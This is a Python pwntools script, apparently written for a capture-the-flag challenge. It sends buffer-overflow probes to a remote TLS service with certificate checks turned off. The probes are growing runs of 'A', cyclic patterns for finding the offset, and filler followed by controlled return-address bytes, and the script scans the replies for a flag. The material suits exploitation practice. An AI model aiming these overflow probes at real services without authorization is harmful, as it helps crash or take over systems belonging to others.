#!/usr/bin/env python3
from pwn import *
import ssl
import socket

context.log_level = 'warn'

HOST = '58fbf0ab4786d7a6.chal.ctf.ae'
PORT = 443

def test_overflow(payload, desc):
    print(f"\n[*] Testing: {desc}")
    print(f"    Payload length: {len(payload)} bytes")
    print(f"    Payload: {repr(payload[:50])}...")
    
    try:
        context_ssl = ssl.create_default_context()
        context_ssl.check_hostname = False
        context_ssl.verify_mode = ssl.CERT_NONE
        
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(3)
        sock.connect((HOST, PORT))
        
        ssl_sock = context_ssl.wrap_socket(sock, server_hostname=HOST)
        
        # Read welcome
        welcome = ssl_sock.recv(4096)
        
        # Send payload
        ssl_sock.send(payload)
        
        # Try to read response
        all_data = b""
        try:
            while True:
                data = ssl_sock.recv(4096)
                if not data:
                    break
                all_data += data
        except socket.timeout:
            pass
        except Exception as e:
            print(f"    [-] Connection error: {e}")
        
        if all_data:
            print(f"    [+] Response ({len(all_data)} bytes):")
            if b"flag" in all_data.lower() or b"ctf" in all_data.lower():
                print(f"    [!!!] FLAG FOUND:")
                print(all_data.decode('latin-1', errors='ignore'))
            else:
                print(f"        {all_data[:200].decode('latin-1', errors='ignore')}")
        else:
            print(f"    [-] No response (crashed or hung)")
        
        ssl_sock.close()
        return all_data
    except Exception as e:
        print(f"    [-] Error: {e}")
        return b""

print("="*60)
print("Testing Buffer Overflow Scenarios")
print("="*60)

# Test gradually increasing sizes
for size in [20, 21, 30, 40, 50, 100, 200, 500, 1000]:
    test_overflow(b"A" * size + b"\n", f"{size}+1 bytes of 'A'")

print("\n" + "="*60)
print("Testing with cyclic pattern to find offset")
print("="*60)

# Use cyclic pattern to find exact offset
pattern = cyclic(100)
test_overflow(pattern, "Cyclic pattern (100 bytes)")

pattern = cyclic(200)
test_overflow(pattern, "Cyclic pattern (200 bytes)")

print("\n" + "="*60)
print("Testing overflow with controlled data")
print("="*60)

# Try to overflow with specific values
test_overflow(b"A" * 20 + b"BBBB" + b"\n", "20 A's + 4 B's")
test_overflow(b"A" * 20 + b"B" * 8 + b"\n", "20 A's + 8 B's (ret addr)")
test_overflow(b"A" * 20 + p64(0x41414141) + b"\n", "20 A's + packed address")

print("\n" + "="*60)
print("Testing without newline (no termination)")
print("="*60)

test_overflow(b"A" * 100, "100 A's (no newline)")
test_overflow(b"A" * 1000, "1000 A's (no newline)")
